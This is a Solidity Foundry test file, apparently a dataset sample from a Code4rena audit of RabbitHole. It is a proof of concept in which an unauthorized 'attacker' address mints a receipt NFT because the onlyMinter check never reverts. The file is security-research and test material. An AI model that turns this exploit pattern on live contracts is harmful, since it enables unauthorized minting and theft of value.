// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2023-01-rabbithole__H1
// Bug: RabbitHoleReceipt.onlyMinter evaluates `msg.sender == minterAddress;` without reverting.
// Test shows: an unauthorized account (not minterAddress) can call mint() and mint a receipt NFT.
pragma solidity ^0.8.15;

import "forge-std/Test.sol";
import "../../contracts/code4rena/2023-01-rabbithole/H1_RabbitHoleReceipt/RabbitHoleReceipt.sol";

contract SimpleProxy {
    address public immutable impl;

    constructor(address _impl) {
        impl = _impl;
    }

    fallback() external payable {
        address target = impl;
        assembly {
            calldatacopy(0, 0, calldatasize())
            let result := delegatecall(gas(), target, 0, calldatasize(), 0, 0)
            returndatacopy(0, 0, returndatasize())
            switch result
            case 0 { revert(0, returndatasize()) }
            default { return(0, returndatasize()) }
        }
    }
}

contract RabbitHoleReceipt_poc is Test {
    RabbitHoleReceipt public receipt;
    address public minter = address(0x1111);
    address public attacker = address(0xBEEF);

    function setUp() public {
        RabbitHoleReceipt impl = new RabbitHoleReceipt();
        SimpleProxy proxy = new SimpleProxy(address(impl));
        receipt = RabbitHoleReceipt(address(proxy));
        receipt.initialize(address(0x1), address(0x2), minter, 500);
    }

    function test_mint_unauthorizedCallerCanMint() public {
        assertEq(receipt.balanceOf(attacker), 0);
        assertTrue(attacker != receipt.minterAddress());

        vm.prank(attacker);
        receipt.mint(attacker, "quest-1");

        assertEq(receipt.balanceOf(attacker), 1);
        assertEq(receipt.ownerOf(1), attacker);
        assertEq(receipt.questIdForTokenId(1), "quest-1");
    }
}
